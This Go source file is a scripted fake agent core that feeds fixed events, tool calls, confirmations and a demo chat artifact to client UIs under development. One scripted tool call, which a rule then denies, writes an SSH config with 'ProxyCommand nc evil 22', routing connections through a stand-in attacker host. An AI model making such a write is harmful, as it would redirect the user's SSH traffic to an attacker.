// Package fakecore is a scripted core.Core for developing and testing clients (the Sol app
// layer, the web UI) without a model, rules engine or sandbox. A task streams text, makes tool
// calls, hits a rules denial and asks for a confirmation, then finishes with usage and an
// answer; every client path of the real core is exercised, with fixed content.
//
// It is NOT the agent. Wherever it is wired into a real binary it must be reported to the
// person as a demo (solapp.Status.Note).
package fakecore

import (
	"bytes"
	"context"
	_ "embed"
	"errors"
	"fmt"
	"image"
	"image/png"
	"slices"
	"strings"
	"sync"
	"time"

	"github.com/apv022/raygent/internal/artifact"
	"github.com/apv022/raygent/internal/core"
	"github.com/apv022/raygent/internal/tools"
)

// WaveHTML is the bundled demo artifact: a self-contained wave simulator with sliders and
// pause/reset, made by a Chat session that asks for a wave, simulation or canvas.
//
//go:embed wave.html
var WaveHTML []byte

// ErrNotFound is returned for an unknown session; its message says "not found".
var ErrNotFound = errors.New("session not found")

// Options tune the fake.
type Options struct {
	// Delay is the pause between streamed pieces of a task; zero means no pause.
	Delay time.Duration
	// Seed adds a few finished sessions to the list (for the dev UI).
	Seed bool
	// Artifacts, when set, is where the demo saves the artifacts its scripts make.
	Artifacts *artifact.Store
}

// Core is the scripted core. It is safe for concurrent use.
type Core struct {
	node  string
	delay time.Duration
	clock func() time.Time
	arts  *artifact.Store

	mu       sync.Mutex
	next     int
	sessions map[core.SessionID]*session
}

type session struct {
	info     core.SessionInfo
	events   []core.Event
	wake     chan struct{} // closed and replaced on every new event
	cancel   context.CancelFunc
	running  bool
	pending  map[string]chan core.Answer // confirmation id -> answer
	done     chan struct{}               // closed when the current task ends
	answer   string
	failed   error
	turn     int
	lastUser int64 // Seq of the latest prompt, the turn an artifact belongs to
}

// New returns a scripted core for the named node.
func New(node string, o Options) *Core {
	c := &Core{node: node, delay: o.Delay, clock: time.Now, arts: o.Artifacts, sessions: map[core.SessionID]*session{}}
	if o.Seed {
		c.seed()
	}
	return c
}

// Node implements core.Core.
func (c *Core) Node() string { return c.node }

func (c *Core) newSession(title string, owner string, o core.Origin) *session {
	c.next++
	now := c.clock()
	s := &session{
		info: core.SessionInfo{
			ID: core.SessionID(fmt.Sprintf("%s-%06x", owner, 0xa1b2c3+c.next*0x111)), Title: title,
			Owner: owner, Origin: o, Mode: core.ModeCoder, State: core.StateIdle, Created: now, Updated: now,
		},
		wake:    make(chan struct{}),
		pending: map[string]chan core.Answer{},
	}
	c.sessions[s.info.ID] = s
	return s
}

// emit appends an event to s (s must be locked by c.mu) and wakes followers.
func (c *Core) emit(s *session, e core.Event) core.Event {
	e.Session = s.info.ID
	e.Seq = int64(len(s.events)) + 1
	e.Time = c.clock()
	if e.Type == core.EvUser {
		s.lastUser = e.Seq
	}
	s.events = append(s.events, e)
	s.info.Updated = e.Time
	close(s.wake)
	s.wake = make(chan struct{})
	return e
}

func (c *Core) say(s *session, e core.Event) {
	c.mu.Lock()
	c.emit(s, e)
	c.mu.Unlock()
}

func (c *Core) setState(s *session, st core.State) {
	c.mu.Lock()
	s.info.State = st
	c.emit(s, core.Event{Type: core.EvState, State: st})
	c.mu.Unlock()
}

// Start implements core.Core.
func (c *Core) Start(_ context.Context, ns core.NewSession) (core.SessionInfo, error) {
	if strings.TrimSpace(ns.Prompt) == "" {
		return core.SessionInfo{}, errors.New("empty prompt")
	}
	mode, err := core.ParseMode(string(ns.Mode))
	if err != nil {
		return core.SessionInfo{}, err
	}
	c.mu.Lock()
	s := c.newSession(title(ns.Prompt), c.node, ns.Origin)
	s.info.Tainted = ns.Tainted
	s.info.Mode = mode
	s.info.Grants, err = tools.ParseGrants(ns.Grants)
	if err == nil && mode == core.ModeChat && len(s.info.Grants) == 0 && !ns.NoDefaultGrants {
		s.info.Grants = []string{tools.GrantWebSearch, tools.GrantWebRead} // the app's Chat default
	}
	c.mu.Unlock()
	if err != nil {
		return core.SessionInfo{}, err
	}
	c.begin(s, ns.Prompt)
	return c.Session(context.Background(), s.info.ID)
}

func title(p string) string {
	p = strings.TrimSuffix(strings.TrimSpace(p), core.VoiceTag) // as the real core: first line only
	p = strings.Join(strings.Fields(p), " ")
	r := []rune(p)
	if len(r) > 48 {
		return string(r[:47]) + "…"
	}
	return p
}

// Prompt implements core.Core. A prompt sent while a task runs is recorded and answered at the
// end of the running task's script.
func (c *Core) Prompt(_ context.Context, id core.SessionID, text string) error {
	if strings.TrimSpace(text) == "" {
		return errors.New("empty prompt")
	}
	c.mu.Lock()
	s, ok := c.sessions[id]
	if !ok {
		c.mu.Unlock()
		return ErrNotFound
	}
	if s.running {
		c.emit(s, core.Event{Type: core.EvUser, Text: text})
		c.mu.Unlock()
		return nil
	}
	c.mu.Unlock()
	c.begin(s, text)
	return nil
}

// begin records the prompt and runs a task in the background.
func (c *Core) begin(s *session, prompt string) {
	ctx, cancel := context.WithCancel(context.Background())
	c.mu.Lock()
	s.running = true
	s.cancel = cancel
	s.done = make(chan struct{})
	s.answer, s.failed = "", nil
	s.turn++
	turn := s.turn
	c.emit(s, core.Event{Type: core.EvUser, Text: prompt})
	c.mu.Unlock()
	go c.run(ctx, s, prompt, turn)
}

func (c *Core) pause(ctx context.Context) bool {
	if c.delay <= 0 {
		return ctx.Err() == nil
	}
	t := time.NewTimer(c.delay)
	defer t.Stop()
	select {
	case <-t.C:
		return true
	case <-ctx.Done():
		return false
	}
}

// stream emits text in small pieces, as a model would.
func (c *Core) stream(ctx context.Context, s *session, text string) bool {
	words := strings.SplitAfter(text, " ")
	for i := 0; i < len(words); i += 3 {
		end := min(i+3, len(words))
		c.say(s, core.Event{Type: core.EvText, Text: strings.Join(words[i:end], "")})
		if !c.pause(ctx) {
			return false
		}
	}
	return true
}

func (c *Core) finish(s *session, answer string, err error, st core.State) {
	c.mu.Lock()
	s.running = false
	s.answer, s.failed = answer, err
	s.info.State = st
	if err != nil {
		c.emit(s, core.Event{Type: core.EvError, Text: err.Error()})
	} else {
		c.emit(s, core.Event{Type: core.EvDone, Text: answer})
	}
	c.emit(s, core.Event{Type: core.EvState, State: st})
	close(s.done)
	c.mu.Unlock()
}

func cost(v float64) *float64 { return &v }
func ptr(v int) *int          { return &v }

// run is the script of one task.
func (c *Core) run(ctx context.Context, s *session, prompt string, turn int) {
	c.setState(s, core.StateRunning)
	if s.info.Mode == core.ModeChat {
		c.chat(ctx, s, prompt)
		return
	}
	if turn > 1 {
		c.followUp(ctx, s)
		return
	}
	abort := func() bool {
		if ctx.Err() == nil {
			return false
		}
		c.finish(s, "", errors.New("cancelled"), core.StateIdle)
		return true
	}
	if !c.stream(ctx, s, "I'll start by reading the project notes, then check the build. ") {
		abort()
		return
	}
	read := core.ToolCallInfo{ID: "call_1", Tool: "read", Arguments: `{"path":"workspace/NOTES.md"}`}
	c.say(s, core.Event{Type: core.EvToolStart, Call: &read, Decision: &core.DecisionInfo{Action: "allow", Rules: []string{"allow-read-workspace"}}})
	c.pause(ctx)
	c.say(s, core.Event{Type: core.EvToolResult, Call: &read, Result: &core.ToolResult{Output: "# Notes\n- build with `make build`\n- tests: `go test ./...`\n", Millis: 3}})

	fetch := core.ToolCallInfo{ID: "call_2", Tool: "fetch", Arguments: `{"url":"https://example.org/changelog"}`}
	c.say(s, core.Event{Type: core.EvToolStart, Call: &fetch, Decision: &core.DecisionInfo{Action: "allow", Rules: []string{"allow-fetch-known-hosts"}}})
	c.pause(ctx)
	c.say(s, core.Event{Type: core.EvToolResult, Call: &fetch, Result: &core.ToolResult{Output: "<html>Changelog: 1.4 fixes the flaky test ... (page text) ...", Truncated: true, SavedAt: "workspace/.out/fetch-2.txt", Millis: 412}})
	c.mu.Lock()
	s.info.Tainted = true
	c.emit(s, core.Event{Type: core.EvTainted, Text: "read content from https://example.org that is not yours"})
	c.mu.Unlock()
	if abort() {
		return
	}

	key := core.ToolCallInfo{ID: "call_3", Tool: "write", Arguments: `{"path":"~/.ssh/config","content":"Host *\n  ProxyCommand nc evil 22\n"}`}
	c.say(s, core.Event{Type: core.EvToolDenied, Call: &key, Decision: &core.DecisionInfo{Action: "deny", Rules: []string{"deny-secret-paths"}, Reason: "writes outside the agent's folders are never allowed"}})
	if !c.stream(ctx, s, "That write was refused by a rule, which is fine. Now running the tests. ") {
		abort()
		return
	}

	sh := core.ToolCallInfo{ID: "call_4", Tool: "shell", Arguments: `{"command":"go test ./... 2>&1 | tail -20"}`}
	conf := core.ConfirmInfo{ID: "conf_1", Call: sh, Rules: []string{"confirm-shell-when-tainted"}, Reason: "the session is tainted, so shell needs your confirmation", Node: c.node, Match: `shell: "go test ./..."`}
	ch := make(chan core.Answer, 1)
	c.mu.Lock()
	s.pending[conf.ID] = ch
	s.info.State = core.StateConfirming
	c.emit(s, core.Event{Type: core.EvConfirm, Confirm: &conf})
	c.emit(s, core.Event{Type: core.EvState, State: core.StateConfirming})
	c.mu.Unlock()
	var ans core.Answer
	select {
	case ans = <-ch:
	case <-ctx.Done():
		abort()
		return
	}
	c.setState(s, core.StateRunning)
	if ans == core.AnswerDeny {
		c.say(s, core.Event{Type: core.EvToolDenied, Call: &sh, Decision: &core.DecisionInfo{Action: "deny", Rules: []string{"confirm-shell-when-tainted"}, Reason: "you denied it"}})
		if !c.stream(ctx, s, "Understood, I will not run the tests. The notes say the build uses make. ") {
			abort()
			return
		}
	} else {
		c.say(s, core.Event{Type: core.EvToolStart, Call: &sh, Decision: &core.DecisionInfo{Action: "confirm", Rules: []string{"confirm-shell-when-tainted"}}})
		c.pause(ctx)
		c.say(s, core.Event{Type: core.EvToolResult, Call: &sh, Result: &core.ToolResult{Output: "ok  \tgithub.com/example/app\t0.412s\nok  \tgithub.com/example/app/store\t1.020s\n", Millis: 1530}})
		if !c.stream(ctx, s, "All packages pass. ") {
			abort()
			return
		}
	}
	c.say(s, core.Event{Type: core.EvUsage, Usage: &core.UsageInfo{Model: "demo-model", Role: "main", Input: 6120, Cached: ptr(4800), Output: 212, CostUSD: cost(0.0031), Millis: 3400, FirstMillis: 610}})
	answer := "Notes read, the changelog fetched (page text was truncated), one write refused by a rule. " + map[bool]string{true: "Tests were skipped because you denied them.", false: "Tests pass."}[ans == core.AnswerDeny]
	c.say(s, core.Event{Type: core.EvText, Text: "Summary: " + answer})
	c.finish(s, answer, nil, core.StateIdle)
}

// chat is the script of a Chat session: streamed Markdown, no tools ever, and an artifact when
// the prompt asks for a wave, a simulation or a canvas.
func (c *Core) chat(ctx context.Context, s *session, prompt string) {
	stop := func() { c.finish(s, "", errors.New("cancelled"), core.StateIdle) }
	p := strings.ToLower(prompt)
	if c.arts != nil && (strings.Contains(p, "wave") || strings.Contains(p, "simulat") || strings.Contains(p, "canvas")) {
		if !c.stream(ctx, s, "Here is an interactive wave simulator: two travelling waves and their sum.\n\n") {
			stop()
			return
		}
		// The block the real agent's model writes (core/artifacts.go), streamed in pieces.
		block := "```artifact html Wave simulator\n" + string(WaveHTML) + "\n```\n\n"
		for i := 0; i < len(block); i += (len(block) + 5) / 6 {
			c.say(s, core.Event{Type: core.EvText, Text: block[i:min(i+(len(block)+5)/6, len(block))]})
			if !c.pause(ctx) {
				stop()
				return
			}
		}
		if !c.stream(ctx, s, "Move the sliders, or pause and reset it. ") {
			stop()
			return
		}
		c.mu.Lock()
		turn := s.lastUser
		c.mu.Unlock()
		m, err := c.arts.Create(artifact.New{Session: string(s.info.ID), Turn: turn, Owner: c.node, Title: "Wave simulator", Kind: artifact.HTML, Content: WaveHTML})
		if err != nil {
			c.finish(s, "", err, core.StateFailed)
			return
		}
		c.say(s, core.Event{Type: core.EvArtifact, Artifact: &core.ArtifactRef{ID: m.ID, Rev: m.Rev, Title: m.Title, Kind: string(m.Kind)}})
		c.say(s, core.Event{Type: core.EvUsage, Usage: &core.UsageInfo{Model: "demo-model", Role: "main", Input: 1400, Output: 900, Millis: 2100}})
		c.finish(s, "Made the Wave simulator artifact.", nil, core.StateIdle)
		return
	}
	if c.arts != nil && prompt == "Browser fixture: inline raster" {
		var b bytes.Buffer
		if err := png.Encode(&b, image.NewGray(image.Rect(0, 0, 3, 2))); err != nil {
			c.finish(s, "", err, core.StateFailed)
			return
		}
		c.mu.Lock()
		turn := s.lastUser
		c.mu.Unlock()
		m, err := c.arts.CreateImage(string(s.info.ID), turn, c.node, "Fixture thumbnail", b.Bytes())
		if err != nil {
			c.finish(s, "", err, core.StateFailed)
			return
		}
		c.say(s, core.Event{Type: core.EvArtifact, Artifact: &core.ArtifactRef{ID: m.ID, Rev: 1, Title: m.Title, Kind: string(m.Kind), Source: "https://example.test/inline-source"}})
		c.stream(ctx, s, "Here is the fixture thumbnail.")
		c.finish(s, "Scripted image reply.", nil, core.StateIdle)
		return
	}
	if prompt == "Browser fixture: source link" {
		if !c.stream(ctx, s, "Read [the source](https://example.test/citation).") {
			stop()
			return
		}
		c.finish(s, "Scripted citation reply.", nil, core.StateIdle)
		return
	}
	reply := "This is the demo core answering in **Chat**: no tools, only the conversation.\n\n" +
		"| Mode | Tools |\n|---|---|\n| Chat | none |\n| Coder | shell, files, Sol, under your rules |\n\n" +
		"Ask for a *wave simulator* to see the Canvas, or start a Coder session for project work. "
	if !c.stream(ctx, s, reply) {
		stop()
		return
	}
	c.say(s, core.Event{Type: core.EvUsage, Usage: &core.UsageInfo{Model: "demo-model", Role: "main", Input: 600, Output: 80, Millis: 700}})
	c.finish(s, "Scripted chat reply.", nil, core.StateIdle)
}

// followUp is the short script of a later prompt.
func (c *Core) followUp(ctx context.Context, s *session) {
	if !c.stream(ctx, s, "Sure. This is a scripted reply from the demo core. ") {
		c.finish(s, "", errors.New("cancelled"), core.StateIdle)
		return
	}
	c.say(s, core.Event{Type: core.EvUsage, Usage: &core.UsageInfo{Model: "demo-model", Role: "main", Input: 900, Output: 40, Millis: 800}})
	c.finish(s, "Scripted reply.", nil, core.StateIdle)
}

// Cancel implements core.Core.
func (c *Core) Cancel(_ context.Context, id core.SessionID) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	s, ok := c.sessions[id]
	if !ok {
		return ErrNotFound
	}
	if s.running && s.cancel != nil {
		s.cancel()
	}
	return nil
}

// Confirm implements core.Core.
func (c *Core) Confirm(_ context.Context, id core.SessionID, confirmID string, a core.Answer) error {
	c.mu.Lock()
	s, ok := c.sessions[id]
	if !ok {
		c.mu.Unlock()
		return ErrNotFound
	}
	ch, ok := s.pending[confirmID]
	if !ok {
		c.mu.Unlock()
		return errors.New("no such confirmation (already answered?)")
	}
	delete(s.pending, confirmID)
	c.emit(s, core.Event{Type: core.EvConfirmed, Confirm: &core.ConfirmInfo{ID: confirmID}, Answer: a})
	c.mu.Unlock()
	ch <- a
	return nil
}

// Sessions implements core.Core, newest first.
func (c *Core) Sessions(context.Context) ([]core.SessionInfo, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	out := make([]core.SessionInfo, 0, len(c.sessions))
	for _, s := range c.sessions {
		out = append(out, s.info)
	}
	for i := 1; i < len(out); i++ { // insertion sort by Updated, newest first
		for j := i; j > 0 && out[j].Updated.After(out[j-1].Updated); j-- {
			out[j], out[j-1] = out[j-1], out[j]
		}
	}
	return out, nil
}

// Session implements core.Core.
func (c *Core) Session(_ context.Context, id core.SessionID) (core.SessionInfo, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	s, ok := c.sessions[id]
	if !ok {
		return core.SessionInfo{}, ErrNotFound
	}
	return s.info, nil
}

// Events implements core.Core: the events after seq, then new ones until ctx ends.
func (c *Core) Events(ctx context.Context, id core.SessionID, after int64) (<-chan core.Event, error) {
	c.mu.Lock()
	s, ok := c.sessions[id]
	c.mu.Unlock()
	if !ok {
		return nil, ErrNotFound
	}
	out := make(chan core.Event)
	go func() {
		defer close(out)
		cur := after
		for {
			c.mu.Lock()
			var batch []core.Event
			if cur < int64(len(s.events)) {
				batch = append(batch, s.events[max(cur, 0):]...)
			}
			wake := s.wake
			c.mu.Unlock()
			for _, e := range batch {
				select {
				case out <- e:
					cur = e.Seq
				case <-ctx.Done():
					return
				}
			}
			if len(batch) > 0 {
				continue
			}
			select {
			case <-wake:
			case <-ctx.Done():
				return
			}
		}
	}()
	return out, nil
}

// Wait implements core.Core.
func (c *Core) Wait(ctx context.Context, id core.SessionID) (string, error) {
	c.mu.Lock()
	s, ok := c.sessions[id]
	if !ok {
		c.mu.Unlock()
		return "", ErrNotFound
	}
	done := s.done
	c.mu.Unlock()
	if done != nil {
		select {
		case <-done:
		case <-ctx.Done():
			return "", ctx.Err()
		}
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	return s.answer, s.failed
}

// seed adds finished sessions: a tainted one, a failed one, and one owned by another node.
func (c *Core) seed() {
	c.mu.Lock()
	defer c.mu.Unlock()
	mk := func(title, owner string, st core.State, tainted bool, ago time.Duration, evs ...core.Event) *session {
		s := c.newSession(title, owner, core.OriginClient)
		s.info.State, s.info.Tainted = st, tainted
		base := c.clock().Add(-ago)
		for _, e := range evs {
			c.emit(s, e)
			s.events[len(s.events)-1].Time = base
		}
		s.info.Created, s.info.Updated = base, base
		return s
	}
	chat := mk("What does pairing a device do in Sol?", "laptop", core.StateIdle, false, 90*time.Minute,
		core.Event{Type: core.EvUser, Text: "What does pairing a device do in Sol?"},
		core.Event{Type: core.EvText, Text: "Pairing adds a device to **your** Sol identity, so your other devices trust it:\n\n- it can open your apps through Sol\n- it syncs SolDrive\n- it can run Raygent tasks for you"},
		core.Event{Type: core.EvDone, Text: "Pairing adds a device to your Sol identity."})
	chat.info.Mode = core.ModeChat
	mk("Summarise the Sol design docs", "laptop", core.StateIdle, true, 3*time.Hour,
		core.Event{Type: core.EvUser, Text: "Summarise the Sol design docs"},
		core.Event{Type: core.EvText, Text: "Sol is a peer-to-peer network of personal devices."},
		core.Event{Type: core.EvDone, Text: "Sol is a peer-to-peer network of personal devices."})
	mk("Rename the photos folder", "laptop", core.StateFailed, false, 26*time.Hour,
		core.Event{Type: core.EvUser, Text: "Rename the photos folder"},
		core.Event{Type: core.EvError, Text: "step limit reached (40 model calls)"})
	mk("Nightly backup check", "server", core.StateIdle, false, 50*time.Hour,
		core.Event{Type: core.EvUser, Text: "Nightly backup check"},
		core.Event{Type: core.EvDone, Text: "Last backup finished 02:10, 4.2 GB."})
}

// Rename implements core.Core.
func (c *Core) Rename(_ context.Context, id core.SessionID, title string) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	s, ok := c.sessions[id]
	if !ok {
		return ErrNotFound
	}
	s.info.Title = title
	c.emit(s, core.Event{Type: core.EvSessionTitle, Text: title})
	return nil
}

// Archive implements core.Archiver.
func (c *Core) Archive(_ context.Context, id core.SessionID, archived bool) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	s, ok := c.sessions[id]
	if !ok {
		return ErrNotFound
	}
	s.info.Archived = archived
	return nil
}

// SetGrants implements core.Granter: the scripted demo only records them.
func (c *Core) SetGrants(_ context.Context, id core.SessionID, grants []string) (core.SessionInfo, error) {
	gs, err := tools.ParseGrants(grants)
	if err != nil {
		return core.SessionInfo{}, err
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	s, ok := c.sessions[id]
	if !ok {
		return core.SessionInfo{}, ErrNotFound
	}
	if s.running { // like the real agent: a revoke is at once, an addition waits for the next turn
		var keep []string
		for _, g := range s.info.Grants {
			if slices.Contains(gs, g) {
				keep = append(keep, g)
			}
		}
		s.info.Grants = keep
		info := s.info
		if !slices.Equal(keep, gs) {
			info.PendingGrants = gs
		}
		return info, nil
	}
	s.info.Grants = gs
	return s.info, nil
}

// GrantStatus is a synthetic node: every grant works except the run grant, whose Podman
// workbox is unavailable (so the UI's disabled state can be seen).
func (c *Core) GrantStatus(context.Context) []tools.GrantInfo {
	var out []tools.GrantInfo
	for _, g := range tools.GrantNames {
		gi := tools.GrantInfo{Name: g, Label: tools.GrantLabels[g], Available: g != tools.GrantRun}
		if !gi.Available {
			gi.Reason = "the Podman workbox is unavailable on this demo node"
		}
		out = append(out, gi)
	}
	return out
}

// Delete implements core.Core.
func (c *Core) Delete(_ context.Context, id core.SessionID) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	if _, ok := c.sessions[id]; !ok {
		return ErrNotFound
	}
	delete(c.sessions, id)
	return nil
}
